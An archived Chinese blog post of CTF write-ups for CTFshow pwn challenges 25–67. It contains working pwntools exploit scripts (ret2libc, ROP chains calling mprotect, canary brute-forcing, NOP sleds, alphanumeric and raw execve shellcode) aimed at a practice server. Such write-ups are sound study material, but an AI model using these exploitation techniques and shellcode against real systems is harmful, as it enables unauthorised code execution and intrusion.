---
title: CTFshow-Pwn-10月记录
author: Meiyouqian
blog_name: 玫幽倩的小博客
blog_url: https://mei-you-qian.github.io/
source_url: https://mei-you-qian.github.io/2025/10/31/CTFshow-Pwn-10%E6%9C%88%E8%AE%B0%E5%BD%95
published_at: '2025-10-30'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- 电子取证
- Web安全
- Pwn
- Reverse
- Writeup
- Hexo
summary: pwn25后边栈溢出学的差不多了，我们来回顾一下把这题ret2libc做了 保护： 跟题目说的一样，只开了个NX保护，而且是动态，可用ret2libc 而且在主函数的ctfshow函数可以找到栈溢出的点 padding=0x88+4
  这边用了一堆的puts函数，直接puts泄露偏移地址了 main = elf.symb...
license: 版权归原作者所有
content_hash: sha256:f71e983ed087e940bf04ebb98bc9ccada432cfbb5aaf7c2d7c7e0f1d520fc40e
---

> **原文标题**：CTFshow-Pwn-10月记录
> **作者 / 博客**：Meiyouqian（[玫幽倩的小博客](https://mei-you-qian.github.io/)）
> **原文链接**：<https://mei-you-qian.github.io/2025/10/31/CTFshow-Pwn-10%E6%9C%88%E8%AE%B0%E5%BD%95>
> **发布日期**：2025-10-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## pwn25

后边栈溢出学的差不多了，我们来回顾一下把这题ret2libc做了

![](./images/01.webp)

保护：

![](./images/02.webp)

跟题目说的一样，只开了个NX保护，而且是动态，可用ret2libc

![](./images/03.webp)

![](./images/04.webp)

而且在主函数的ctfshow函数可以找到栈溢出的点

padding=0x88+4

![](./images/05.webp)

这边用了一堆的puts函数，直接puts泄露偏移地址了

main = elf.symbols[“main”]

puts_plt = elf.plt[“puts”]

puts_got = elf.got[“puts”]

payload1=b’a’*padding+p32(puts_plt)+p32(main)+p32(puts_got)

这边还是一模一样的做法，我们直接将puts_got的值作为参数让puts输出出来

puts = u32(io.recvuntil(“\xf7”)[-4:])

于是在截断后我们就可以利用libcsearcher库直接找到libc库了

然后搞到基地址之后system和/bin/sh就都有了

来写代码吧

```
from pwn import *
from LibcSearcher import *
context.log_level="debug"
io=remote("pwn.challenge.ctf.show",28246)
elf=ELF("./pwn25")

main=elf.symbols["main"]
puts_plt=elf.plt["puts"]
puts_got=elf.got["puts"]
padding=0x88+4

payload1=b"a"*padding+p32(puts_plt)+p32(main)+p32(puts_got)
io.sendline(payload1)
puts=u32(io.recvuntil("\xf7")[-4:])

libc=LibcSearcher("puts",puts)
libc_base=puts-libc.dump("puts")
system=libc_base+libc.dump("system")
bin_sh=libc_base+libc.dump("str_bin_sh")

payload2=b"a"*padding+p32(system)+p32(0)+p32(bin_sh)
io.sendline(payload2)

io.interactive()
```

![](./images/06.webp)

OK这种标准的puts泄露的ret2libc没问题了

ctfshow{46745696-6f63-4d80-ab0e-f4c383b64575}

## pwn49

## ![](./images/07.webp)

先去了解所谓的mprotect（）函数

```
#include <unistd.h>
#include <sys/mmap.h>
int mprotect(const void *start, size_t len, int prot);
```

得知其主要是可以用来修改一段指定内存区域的保护属性。

![](./images/08.webp)

第三个参数的prot权限还是经典的4+2+1，即rwx

所以应该蛮好理解的，就是三个参数分别对应开头地址、长度、修改的保护属性数字（0-7）

主要是一个拿来改保护属性的函数

成功时返回 0；失败时返回 -1，并设置 `errno`来指示错误原因

保护：

![](./images/09.webp)

32位，开了NX和栈金丝雀保护

![](./images/10.webp)

静态的，不能用libc了

![](./images/11.webp)

![](./images/12.webp)

简单来说就是不能简单地进行栈溢出了，因为存在有检测环节，除非绕过，否则栈溢出无效

![](./images/13.webp)

这边检测出来有栈金丝雀纯是checksec问题，其实没有的（）

溢出点：

![](./images/14.webp)

![](./images/15.webp)

padding=0x12+4

题目无system，无/bin/sh，不能用libc

又知道这一题让我们用mprotect，既然能构造栈溢出了，那么mprotect可以给我们可写可读可执行的（7）能力，我们就能直接打shellcode了

先搜一下这个函数

![](./images/16.webp)

没什么问题mprotect_addr=0x0806CDD0

然后找一下mprotect的三个参数，首先是要写到哪边

ctrl+s调出程序的段表

![](./images/17.webp)

选择.got.plt作为更改的程序

因为这个`.got.plt`在程序加载时的地址是固定的（静态链接时确定）。攻击者可以提前知道目标函数（如 `printf`）的 GOT 条目在内存中的确切位置，这比在堆栈上寻找动态变化的地址要容易得多。

同时我们劫持 `.got.plt`后，不需要复杂的操作来触发执行流转向。你只需要等待程序正常地调用被你覆盖的那个库函数，劫持就会自动发生。

所以这个会作为mprotect的第一个参数地址，got_plt=0x080DA000

然后长度我们写个0x1000，保证能写即可

最后保护属性当然是0x7了

这边注意我们要传三个参数，必须用一下pop寄存器，否则执行完这个函数会直接回到栈顶，无法读取三个参数

![](./images/18.webp)

有了这个，我们就能平稳地接受这仨参数，然后执行mprotect的函数任务

![](./images/19.webp)

所以这三个很关键，我们在传参前要先返回这个的头地址，即0x08061C3B，辅助我们填参

之后修改完权限我们当然要直接去读写执行那个改完的东西了

我们选一个read函数

![](./images/20.webp)

read函数也是三个参数，所以需要再次调用pop那仨

read的三个参数分别代表着fd、buf、size

read地址：0x0806BEE0

pop地址：0x08056194

fd直接0读取就行

buf得是刚刚写的地方0x80DA000

size就是大小，无所谓随便填大点就是了

于是我们可以构造payload：

首先栈溢出、然后跳到mprotect的位置，接下来返回pop三个寄存器，然后把三个参数填入，成功修改0x80DA000地址的保护属性，可以写了

然后我们去读取一下这个地方的内容，直接read，pop然后三个参数fd、buf，size，最后返回buf的地方

现在程序会读这个地了，我们就需要构造shellcode传进去了

这反而是最简单的一步了，我们只需要直接shellcode=asm(shellcraft.sh())就完事了

好我们去写一下代码

```
from pwn import *
context(os = 'linux', arch = 'i386', log_level = 'debug')
io=remote("pwn.challenge.ctf.show",28121)

padding=0x12+4
mprotect_addr=0x0806CDD0
pop_3=0x008061C3B
got_plt=0x080DA000
size=0x1000
prot=0x7

read_addr=0x0806BEE0
fd=0

shellcode=asm(shellcraft.sh())

payload =b"a"*padding+p32(mprotect_addr)+p32(pop_3)+p32(got_plt)+p32(size)+p32(prot)
payload+=p32(read_addr)+p32(pop_3)+p32(fd)+p32(got_plt)+p32(size)+p32(got_plt)

io.sendline(payload)
io.sendline(shellcode)

io.interactive()
```

![](./images/21.webp)

得到flag：ctfshow{91e14279-f90a-4528-b727-a5c8387dfe3c}

## pwn50

![](./images/22.webp)

好像哪里不一样了

保护：

![](./images/23.webp)

保护没啥可看的，还是差不多不让写shellcode而已

![](./images/24.webp)

哦？有点不一样似乎是在指这个，因为变成了动调，可以用libc库了

![](./images/25.webp)

简洁的main函数

![](./images/26.png)

溢出点变成了ctfshow函数中的gets函数

padding = 0x20+8

无system，无/bin/sh，能libc，那我为什么不直接libc？这不是和pwn46一模一样的题目吗？我们改改信息地址即可

ROPgadget –binary “pwn50” –only “pop|ret”

![](./images/27.webp)

rdi=0x004007e3

ret=0x004004fe

![](./images/28.webp)

这边问题主要是libcsearcher找不到这个libc库

太麻烦了libc = ELF(“/lib/x86_64-linux-gnu/libc.so.6”)

这边其实主要肯定不是让我们直接逃课ret2libc，估计是想让我们去libc调mprotect，但是我搞不到这个libc库，麻烦死了

这边的知识点主要是在ROPgadget找不到单独的rdi和rsi的pop时，如何从libc中获取

![](./images/29.webp)

> （这题我就是出不来，不管是不是本地开libc，甚至直接copy别人的wp也出不来，跳了）

我发现在ctfshow的虚拟机能做，可能是libcsearcher的原因吧

这边甚至可以选10种库

![](./images/30.webp)

因为是64位的我们选1

```
from pwn import *
from LibcSearcher import *
elf = ELF('./pwn50')
p = remote('pwn.challenge.ctf.show',28306)

putsplt = elf.plt['puts']
putsgot = elf.got['puts']
main_addr = elf.sym['main']
rdi_addr = 0x4007e3
ret_addr = 0x4004fe
payload1 = b'b' * 40 + p64(rdi_addr) + p64(putsgot) + p64(putsplt) + p64(main_addr)

p.sendlineafter(b'Hello CTFshow\n',payload1)
puts_addr = u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
print(hex(puts_addr))

libc = LibcSearcher('puts',puts_addr)
base = puts_addr - libc.dump('puts')
system_addr = base + libc.dump('system')
binsh_addr = base + libc.dump('str_bin_sh')

payload2 = b'a' * 40 + p64(ret_addr) + p64(rdi_addr) + p64(binsh_addr) + p64(system_addr)
p.sendline(payload2)

p.interactive()
```

![](./images/31.webp)

弥补空缺

## pwn51

![](./images/32.webp)

保护：

![](./images/33.webp)

这边只开了NX，是个动态的32位程序

main函数太复杂了，我们先nc尝试一下

![](./images/34.webp)

![](./images/35.webp)

这边可以发现变的奇怪了，只要输入I就会自己先补齐后边的ronman

所以虽然只允许我们输入20个，我们却能1变7

![](./images/36.webp)

![](./images/37.webp)

![](./images/38.webp)

就能把这个0x6C+4挤满

所以只要输入16个I就满了

![](./images/39.webp)

到这就好

![](./images/40.webp)

system=0x0804902E

```
from pwn import *
context.log_level="debug"
io=remote("pwn.challenge.ctf.show",28166)
system=0x0804902E
payload=b"I"*16+p32(system)

io.sendline(payload)
io.interactive()
```

![](./images/41.webp)

ctfshow{4e359fed-acca-4424-a7f1-811f600a4200}

## pwn52

![](./images/42.webp)

保护：

![](./images/43.webp)

就开了NX，没什么保护，32位（亲切）

动态的

我们放ida看看

![](./images/44.webp)

![](./images/45.webp)

![](./images/46.webp)

gets函数溢出

padding=0x6C+4

然后看到有个flag函数

![](./images/47.webp)

一定要a1==876且a2==877才显示内容

所以我们就要调用这个函数的时候传俩参数过去呗

![](./images/48.png)

flag_addr=0x08048586

写代码

```
from pwn import *
context.log_level="debug"
io=remote("pwn.challenge.ctf.show",28266)

padding=0x6C+4
flag_addr=0x08048586

payload=b"a"*padding+p32(flag_addr)+p32(0)+p32(876)+p32(877)
io.sendline(payload)
io.interactive()
```

![](./images/49.webp)

得到flag

ctfshow{afe530fc-175e-41f9-9f42-8ac67e3510d0}

## pwn53

![](./images/50.webp)

保护：

![](./images/51.webp)

32位，保护就开了个NX，动态

但是在本地我们可以看到有栈金丝雀函数

![](./images/52.webp)

这边是模拟的栈金丝雀效果，但是这个是静态的，相对好不少，虽然一样要爆破

![](./images/53.webp)

![](./images/54.webp)

溢出点明显在这边

后门函数也很好找，就在flag函数

![](./images/55.webp)

所以我们第一步就是暴力破解canary

![](./images/56.webp)

我们这边程序会读取s1的内容与全局变量global_canary的值进行对比，如果不相等就代表栈被破坏，直接gg，所以需要爆破这四个字节，爆出来之后，再通过read函数的漏洞栈溢出返回flag函数地址

为了破解Canary，因为他一般是4字节，所以我们要逐字节去破解

先初始化，后边大循环4次

内部就一个个试，一个个试过来到底谁是真正的Canary值，主要是因为这边是静态的

一个字节占 8 位最大为 0xff，十进制就是255，所以遍历0-255也就是range(256)

每次都连接，直到成功得到所谓的Canary值，直到我们得到它才停

![](./images/57.webp)

这边第一个填的数字会影响到我后边能往buf里塞多少东西，所以不能填小了，填个200大一点。当然也可以写-1，直接整数溢出变成0xFFFFFFF了

填完200之后就可以开始爆破，一直到得到正确的值

```
canary = b''
for i in range(4):
    for guess in range(256):
        io = remote("pwn.challenge.ctf.show",28178)
        io.sendlineafter('>','200')
        payload = cyclic(0x30 - 0x10) + canary + p8(guess)
        io.sendafter('$ ',payload)
        answer = str(io.recv())
        if "Canary Value Incorrect!" not in answer:
            canary += p8(guess)
            break
        else:
            io.close()
```

![](./images/58.webp)

得到了就好做了，这边难点就是爆破掉这个静态的Canary，这边可以看到buf到s1的偏移值为0x20，所以0x20就溢出了，下边的数据会到s1去

s1是canary是参数，所以我们先搞0x20溢出，然后后边紧跟爆出来的canary就可以避开检测了

0x10这边canary差不多4个，然后我还要避开之后继续溢出，就是0x10+4-4

所以这边填完爆出来的canary就应该再填个0x10个数据

然后跟上flag函数

elf = ELF(‘./pwn53’)

flag = elf.sym[‘flag’]

OK我们来写代码

```
from pwn import *
p = remote("pwn.challenge.ctf.show",28299)

canary = b''
for i in range(4):
    for guess in range(256):
        p = remote("pwn.challenge.ctf.show",28299)
        p.sendlineafter('>','200')
        payload = cyclic(0x30 - 0x10) + canary + p8(guess)
        p.sendafter('$ ',payload)
        answer = str(p.recv())
        if "Canary Value Incorrect!" not in answer:
            canary += p8(guess)
            break
        else:
            p.close()
p = remote('pwn.challenge.ctf.show',28299)
elf = ELF('./pwn53')
flag = elf.sym['flag']
payload = cyclic(0x30 - 0x10) + canary + p32(0)*4 + p32(flag)
p.sendlineafter('>','-1')
p.sendafter('$ ',payload)
p.interactive()
```

![](./images/59.webp)

ctfshow{d63a0605-5f68-40ab-b304-399fef5c3469}

## pwn54

![](./images/60.webp)

保护：

![](./images/61.webp)

看看主函数：

![](./images/62.webp)

flag函数就在下边，我们只要让strcmp(s1,s)为0即可

这边s1是填进去的，s是自带的

溢出点在于

![](./images/63.webp)

这个v5可以写无数位

而后边的puts函数又会输出v5

puts函数会一直输出直到遇到换行符或者空白，所以只要password前面全部都塞满了垃圾，把换行符和空白全部填满垃圾，puts函数就能一直输出

![](./images/64.webp)

而v5后边就是是，所以会一起把后边s里的password输出出来

我直接传0x160个a，就直接会把密码给puts出来

![](./images/65.png)

看见把密码直接吐出来了，那我们再来一遍把这个填进去就好啦

![](./images/66.webp)

ctfshow{ae5e8247-9132-474f-a404-136b2520ed8e}

## pwn55

![](./images/67.webp)

保护：

![](./images/68.webp)

这边可以看到是32位的，只开了NX保护

![](./images/69.webp)

![](./images/70.webp)

![](./images/71.webp)

可以看到ctfshow函数里存在栈溢出漏洞0x2C+4

![](./images/72.webp)

那我肯定是定位到flag函数的

这边可以看到会把flag内容填到s里

读取有条件，那就是flag1 && flag2 && a1 == 0xBDBDBDBD

![](./images/73.webp)

flag1和flag2的值在这边

![](./images/74.webp)

![](./images/75.webp)

flag1只要调用函数就直接是1了，flag2则需要我们先调用flag1的函数，后边再以0xACACACAC作为参数调用一次flag2的函数

![](./images/76.webp)

这两步做完之后调用参数为0xBDBDBDBD的flag函数即可

很简单，三个函数传两个参数即可

![](./images/77.webp)

![](./images/78.png)

![](./images/79.png)

写代码：

```
from pwn import *
context.log_level="debug"
io=remote("pwn.challenge.ctf.show",28194)
flag1=0x08048586
flag2=0x0804859D
flag=0x8048606
padding=0x2C+4
payload=b"a"*padding+p32(flag1)+p32(flag2)+p32(flag)+p32(0xACACACAC)+p32(0xBDBDBDBD)
io.sendline(payload)
io.interactive()
```

![](./images/80.webp)

ctfshow{a160b4f4-f733-4bf2-b2aa-288c6ee77c65}

## pwn56

![](./images/81.webp)

shellcode？

保护：

![](./images/82.webp)

静态还是32位还没有NX，这不是爽飞了

![](./images/83.webp)

![](./images/84.webp)

这题纯是展示题，给你展示一下32位的shellcode长啥样

![](./images/85.webp)

先把h、//sh、/bin先后逐一压入栈，以保证之后调用顺序会是/bin//sh，然后还避免了引入空字节

然后把这个指针的值给赋给EBX寄存器，保证接下来会是第一个参数指向文件路径，后边把11，也就是execve的系统调用号给压入栈

接下来调用的时候就提权了

![](./images/86.webp)

具体没什么好说的，就是展示题而已

ctfshow{010baf1d-dcfa-4c19-948a-0c62b0e6b715}

## pwn57

![](./images/87.webp)

也是个展示题

![](./images/88.webp)

![](./images/89.webp)

64位会麻烦很多，很多很多

上来先把RAX的值压入栈，也不知道是多少，先利用栈操作调整RSP

然后我们清空rdx和rsi

后边字节一起把”/bin//sh”的小端序ASCII值传给rbx，两个斜杠方便64位系统处理

在后边就把这个rbx给压入栈，然后再将栈指针rsp也压进去

然后现在的栈指针就会指向这个rbx

现在把栈顶的值弹出给rdi，那rdi就会是/bin//sh了

后边我们只需要把这个execve的系统调用号0x3B给移动到al，即rax的低八位

然后我们执行系统调用的时候就会执行一个参数为/bin//sh的execve函数

即成功启动一个shell

至于flag获取跟上题一样，直接cat就是了

![](./images/90.webp)

ctfshow{85cdc998-5ceb-4129-a991-c1aa086b0aa2}

## pwn58

## ![](./images/91.webp)

保护：

![](./images/92.webp)

跟题目说的一样，是32位无限制的

无RX，所以我们可以直接构造shellcode，会方便很多

main函数不能反编译，那我们只能看汇编语言了

![](./images/93.webp)

main函数这边会call去ctfshow函数

![](./images/94.png)

![](./images/95.webp)

这个ctfshow函数好啊，自带gets函数，还会return出来，我们直接在这边构造shellcode填进去

好像现在的shellcode都是直接shellcraft的，也没试过直接写汇编

```
from pwn import *
context.log_level="debug"
io=remote("pwn.challenge.ctf.show",28249)
shellcode=asm(shellcraft.sh())
io.sendline(shellcode)
io.interactive()
```

![](./images/96.webp)

直接就可以cat到了

ctfshow{740043b5-e5fc-4935-a2c0-66f6b05788d5}

## pwn59

![](./images/97.webp)

没什么区别，依旧保护全关

![](./images/98.webp)

这边直接看main函数吧

![](./images/99.webp)

main函数这边还是会调用ctfshow这个函数

![](./images/100.webp)

那我们还是在这个地方写shellcode，一模一样

```
from pwn import *
context.log_level="debug"
io=remote("pwn.challenge.ctf.show",28288)
shellcode=asm(shellcraft.sh())
io.sendline(shellcode)
io.interactive()
```

![](./images/101.webp)

欸失败了

其实是这个地方没说明要构造64位的shellcode，什么都不写默认构造32位的

所以代码应该如下：

```
from pwn import *
context.log_level="debug"
context.arch='amd64'
io=remote("pwn.challenge.ctf.show",28288)
shellcode=asm(shellcraft.sh())
io.sendline(shellcode)
io.interactive()
```

![](./images/102.webp)

这边可以得到flag

ctfshow{2830b7cb-4e16-4be2-b01b-17ac242d90e9}

## pwn60

![](./images/103.webp)

入门难度的shellcode

这边还是先看保护：

![](./images/104.webp)

这边依旧全无，只要开RX基本上就和shellcode无关了

![](./images/105.webp)

![](./images/106.webp)

会把s的内容复制到buf2里边去，但是不清楚哪里会执行，我们动调vmmap看看

![](./images/107.webp)

这边可以看到在0x8048000到0x8049000这边才有可执行权限

![](./images/108.webp)

这特么是啥，为什么老版本显示有权限，新版本显示没权限，这啥道理

![](./images/109.webp)

好像是这样子

![](./images/110.webp)

我去，用ctfshow自带的还真出现了，那我们以后做ctfshow都用这个虚拟机了

然后继续看看

所以我们这边可以做到讲漏洞程序shellcode写在这个地方，这个地方也是可执行的，但是到让他执行还有一步，就是精准投到执行的部分，也就是让他填到返回地址上去。

如果不填到返回地址CPU会弹回 main 函数。但如果返回地址被覆盖为shellcode的地址（`buf_addr`），CPU就会跳转到`buf_addr`处，并将那里的数据当作指令来执行。此时，shellcode就从数据变成了被执行的代码。

大概明白意思之后，我们就明确了目标：

“找到偏移量，找到s到ret的长度”

![](./images/111.webp)

这边可以直接往多了输入，然后看在哪里崩溃

cyclic 200

发现没跑完就停了

![](./images/112.webp)

就跑到这边，那我们直接

r < <(echo ‘aaaabaaacaaadaaae…’)

![](./images/113.webp)

崩溃完看看停哪了，查看 EIP（32位系统）或 RIP（64位系统）寄存器的值

info registers eip

![](./images/114.webp)

其实也不用输命令看，这不直接看见了吗

然后cyclic -l 0x62616164

![](./images/115.webp)

数一下，偏移量就是112

所以我们写的命令一开始是shellcode，但是不知道shellcode多长，所以后边补齐112

shellcode = asm(shellcraft.sh())

payload = shellcode.ljust(112, b”a”) + p32(buf_addr)

所以我们代码的核心部分payload是需要shellcode,ljust()补齐的

好现在我们可以直接写payload了

```
from pwn import *
context.log_level ="debug"
context.arch = "i386"
io=remote("pwn.challenge.ctf.show",28150)
buf_addr=0x0804A080
shellcode=asm(shellcraft.sh())
payload=shellcode.ljust(112,b"a")+p32(buf_addr)
io.sendline(payload)
io.interactive()
```

![](./images/116.webp)

ctfshow{3e5013bd-bd3a-4a82-ad25-a2326a24770a}

## pwn61

![](./images/117.webp)

保护：

![](./images/118.webp)

带pie了老铁，地址随机化，但是没开NX，可以直接执行

![](./images/119.webp)

![](./images/120.png)

这边溢出很好找，就是gets函数的v5有溢出而已

虽然有PIE随机地址，但printf会打印出v5的指针，也就是我们溢出部分的指针

![](./images/121.webp)

可以看到每一次输出的是不一样的，我们不能直接拿，需要去截取

r.recvuntil(‘[‘)

addr=r.recvuntil(‘]’,drop=True)#这意味着不截取最后的”]“

那我们一开始想的肯定是直接先栈溢出，然后去这个v5的地方，再填入我们的shellcode

payload直接这样子大功告成

但是发现不行，原因在于shellcode太长，v5装不下

![](./images/122.webp)

此外这边调用完gets函数之后啊，main函数下边有个leave

![](./images/123.webp)

所以这个leave函数会直接释放栈空间

我们不能在leave前写，不然全释放完了，我们必须在leave之后写

v5长度：0x10 + 8（保存的rbp）+ 8（返回地址）

所以我们的payload需要先溢出，然后去v5地址，要写在v5长度0x10+8之后，再往后8位的位置，我们写到返回地址之后，这边就没有人截断我们的shellcode了

![](./images/124.webp)

主要是由于我们这边没有NX保护才能这样子干

```
from pwn import *
context(arch="amd64",log_level="debug")
io=remote("pwn.challenge.ctf.show",28225)

io.recvuntil("[")
addr=io.recvuntil("]",drop=True)
addr=int(addr,16)
padding=0x10+8
shellcode=asm(shellcraft.sh())
payload=b"a"*padding+p64(addr+padding+8)+shellcode
io.sendline(payload)
io.interactive()
```

这边一定注意addr=int(addr,16)这一步，截断之后要记得转化类型，eval也可以，或许更好一点（eval的话直接addr=eval(addr)即可）

![](./images/125.webp)

ctfshow{1788a3fa-70ba-45c3-b2a3-2fcbb38ce75f}

## pwn62

![](./images/126.webp)

保护：

![](./images/127.webp)

保护跟上一题一样，但是PIE，然后没NX，依旧shellcode

![](./images/128.webp)

主函数看起来都差不多，一定要说的话可能只是跟刚刚比gets换成了read

![](./images/129.png)

依旧溢出是 0x10+8

main函数后的leave还在，所以我们还是得等ret之后再写

但是不能按刚刚的算法做了

因为这边read只允许我们输入0x38个

我们这边已经溢出花了0x18个，然后返回地址加上直接花了0x20个了

所以我们只有0x18个可以用，也就是24字节内的shellcode

:::info
32 位 短字节 shellcode -> 21 字节 \x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\xcd\x80

:::

:::info
64 位 较短的 shellcode -> 23 字节 \x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05

:::

正好有，写进去

```
from pwn import *
context(arch="amd64",log_level="debug")
io=remote("pwn.challenge.ctf.show",28208)

io.recvuntil("[")
addr=io.recvuntil("]",drop=True)
addr=eval(addr)
padding=0x10+8
shellcode=b'\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05'
payload=b"a"*padding+p64(addr+padding+8)+shellcode
io.sendline(payload)
io.interactive()
```

![](./images/130.webp)

ctfshow{483688cd-38f3-4c96-b296-9e21a1fd86f3}

## pwn63

![](./images/131.webp)

保护：

![](./images/132.webp)

这边可以看到依旧是一模一样

![](./images/133.webp)

跟我想的一样，38变成了37

因为我网上搜到的64位最小都是23位，再小就没得小了

所以这边蛮合理的，那我们刚刚就是这样子啊，完全没区别

还是一样做就行，代码一模一样

![](./images/134.webp)

因为代码完全一样，所以就不贴了

ctfshow{0b6f6c3a-0709-4945-836f-0019bbffd709}

## pwn64

![](./images/135.webp)

保护：

![](./images/136.webp)

这边可以看到开了NX，但是根据题目的意思似乎是还是要用shellcode的意思。32位

![](./images/137.webp)

原来是用了mmap函数

![](./images/138.webp)

给我们开辟了一块可读可写可执行的区域，buf是这块内存的起始地址

而且我们写的东西是直接进buf存着的啊

所以我们直接写shellcode就好啦

```
from pwn import *
context(arch="i386",log_level="debug")
io=remote("pwn.challenge.ctf.show",28133)
shellcode=asm(shellcraft.sh())
io.sendline(shellcode)
io.interactive()
```

![](./images/139.webp)

ctfshow{5871c9cf-9f03-4f0d-adea-b241dce7d79b}

## pwn65

![](./images/140.webp)

保护：

![](./images/141.webp)

给我发个好人卡然后.got和.got.plt全部不可写，这。。

还不让反编译

![](./images/142.webp)

![](./images/143.webp)

那我们只能直接看汇编语言了

![](./images/144.webp)

在我们input之后会有一个write和一个read

![](./images/145.png)

还有检测环节，我们input进去的必须是在（0x60,0x7A]|(0x40,0x5A]|(0x2F,0x5A])

对应着ASCII码，我们输入的只能是小写字母a-z＋大写字母A-Z＋数字0-9

所以我们这边需要改造我们的shellcode

想做到这一步需要用alpha3这个工具

![](./images/146.webp)

第一步生成shellcode：sc

![](./images/147.webp)

```
from pwn import *
context.arch='amd64'
sc = asm(shellcraft.sh())
with open('sc', 'bw') as f:
	f.write(sc)
```

有了sc之后我们将其转化为字符串形式

```
python2 ./ALPHA3.py x64 ascii mixedcase rax --input="sc"
```

需要放到alpha3的文件夹里

![](./images/148.webp)

得到字符串形式的shellcode

```
Ph0666TY1131Xh333311k13XjiV11Hc1ZXYf1TqIHf9kDqW02DqX0D1Hu3M2G0Z2o4H0u0P160Z0g7O0Z0C100y5O3G020B2n060N4q0n2t0B0001010H3S2y0Y0O0n0z01340d2F4y8P115l1n0J0h0a070t
```

然后我们将这个shellcode写入代码

注意这边不能用sendline，我们必须使用send

避免sendline会最后输出的\n

```
from pwn import *
context(arch="amd64",log_level="debug")
io=remote("pwn.challenge.ctf.show",28196)

payload=b'Ph0666TY1131Xh333311k13XjiV11Hc1ZXYf1TqIHf9kDqW02DqX0D1Hu3M2G0Z2o4H0u0P160Z0g7O0Z0C100y5O3G020B2n060N4q0n2t0B0001010H3S2y0Y0O0n0z01340d2F4y8P115l1n0J0h0a070t'
io.send(payload)
io.interactive()
```

![](./images/149.webp)

ctfshow{a6af34ee-2497-43a0-9254-41bf40cd31f8}

## pwn66

![](./images/150.webp)

保护：

![](./images/151.webp)

让我们用shellcode结果开了NX吗（？），我猜测可能有mmap这种函数提权

我们先看看main函数

![](./images/152.webp)

果然存在mmap，还是7：rwx状态

![](./images/153.webp)

主要是多了一个check部分，这个部分不满足就会回显ERROR然后直接exit了

其实就是验证说最后的payload里的字符是不是都在这个unk_400F20里，都在就过，没有就不许过

![](./images/154.webp)

大概是这个内容，但是这里边连b都没有啊？

我们可以不能直接用，估计得避开这个绕过了

![](./images/155.webp)

观察到这边的read函数虽然会读0x200个内容

但是内部的check循环是while写的

while只要碰到\x00就停掉了

所以我们只要构造个上来就是\x00的，然后后边加上shellcode就行了，避开了check函数

但是不能只写\x00，必须是合法的汇编语言

我们写\x00B\x00即可

```
from pwn import *
context(arch="amd64",log_level="debug")
io=remote("pwn.challenge.ctf.show",28298)
front=b"\x00B\x00"
shellcode=asm(shellcraft.sh())
payload=front+shellcode
io.sendline(payload)
io.interactive()
```

![](./images/156.webp)

ctfshow{e5aa8a12-ee38-4a36-8f25-7ead69b7d665}

## pwn67

![](./images/157.webp)

保护：

![](./images/158.webp)

开了栈金丝雀，没开NX

32位。。nop雪橇？

![](./images/159.webp)

没看懂

![](./images/160.webp)

噢就是搞了一个完全不干事的滑梯，用\x90填满，然后只要落到这个里边就直接飞到shellcode，明白了

![](./images/161.webp)

这边可以观察到需要我们输入两次，一个放到seed里了，一个直接就要我们输入地址放到v5中，甚至还会执行v5（），也就是从这个地址开始执行。

最后还输出了函数query_position地址

过去看看

![](./images/162.webp)

这是个什么样子的函数呢，返回的是v1的地址加上一个（-668，668）的一个v2

因为我知道这个position的地址，这个地址是由&v1+v2得到的，我也知道v2的大概区间，所以我可以算出来&v1肯定在一已知的区间里

又因为v1是在query_position函数ebp-0x15的位置

由于我也能知道&seed相对于&v1的固定偏移

所以&seed也会在一个区间里

只要我们把大量NOP放在shellcode前，就能有效扩大落脚点，落到那一片就能执行shellcode了

我们要把整个v2都给NOP了，所以NOP写个1336

![](./images/163.webp)

我只要我的落点在（v1，v1+1336），就能有效确保它落在了nop sled上，于是直接滑雪橇过去了

于是第一个payload就是构造这个滑道，前边会铺满\x90的雪花，然后铺1336个之后迎接我们的shellcode

payload=b’\x90’*1336+asm(shellcraft.sh())

确定了第一个payload之后我们就要确定第二个payload写啥了

第二个是我们执行的位置，也就是这个（v1，v1+1336）

> 栈首先是将调用main函数的函数的ebp压到栈顶，然后push了一个ebx和一个ecx，接着由将esp减少了0x1010，此时栈顶为ebp-0x4-0x4-0x1010，32位一个存储单元4字节。然后呢，又有了esp减去了8，push了一个eax和0，这时栈顶位ebp-0x4-0x4-0x1010-0x8-0x4-0x4。之后呢运行过setbuf函数，esp又增加了0x10，此时esp为ebp-0x4-0x4-0x1010-0x8-0x4-0x4+0x10=ebp-0x4-0x4-0x1010。再然后esp又减去了0xc，并且又push了一个eax，那么此时栈顶为ebp-0x4-0x4-0x1010-0xc-0x4。执行完srand函数之后esp又增加了0x10，那么此时的栈顶为ebp-0x4-0x4-0x1010-0xc-0x4+0x10=ebp-0x4-0x4-0x1010。之后调用完Louding函数和acquire_satellites函数就是*query_position函数了。从IDA反编译结果在*query_position函数中就可以看到局部变量相对query_position函数ebp的位置了。

![](./images/164.webp)

从栈我们可以看出来v1距离seed的位置是0x15+0x4+0x4+0x10=0x2d

根据刚刚的结论position=&v1+v2=&v1+random-668(random∈(0,1336))

所以&v1=position+668-random，&seed=&v1+0x2d=position+0x2d+668-random

我们刚刚的nop大军和shellcode是写在seed里边的

那我们就可以将position+0x2d+668输进v5，因为position+0x2d+668=&seed+random，由于我们seed大小是0x1000=4096，而random是0~1336，所以可以放心加

![](./images/165.webp)

所以第二个payload发的是position + 0x2d + 668，这个position直接截取就是了

明白了之后直接写代码

```
from pwn import *
context(arch="i386",log_level="debug")
io=remote("pwn.challenge.ctf.show",28208)

io.recvuntil("location: ")
addr = eval(io.recvuntil("\n",drop=True))
shellcode=asm(shellcraft.sh())
payload1=b"\x90"*1336+shellcode
io.recvuntil("?\n> ")
io.sendline(payload1)

shell=addr+0x2D+668
payload2=hex(shell)
io.sendline(payload2)
io.interactive()
```

![](./images/166.webp)

ctfshow{cf023956-7f21-45ff-8529-ef32bfb1808f}

## pwn68

![](./images/167.webp)

保护：

![](./images/168.webp)

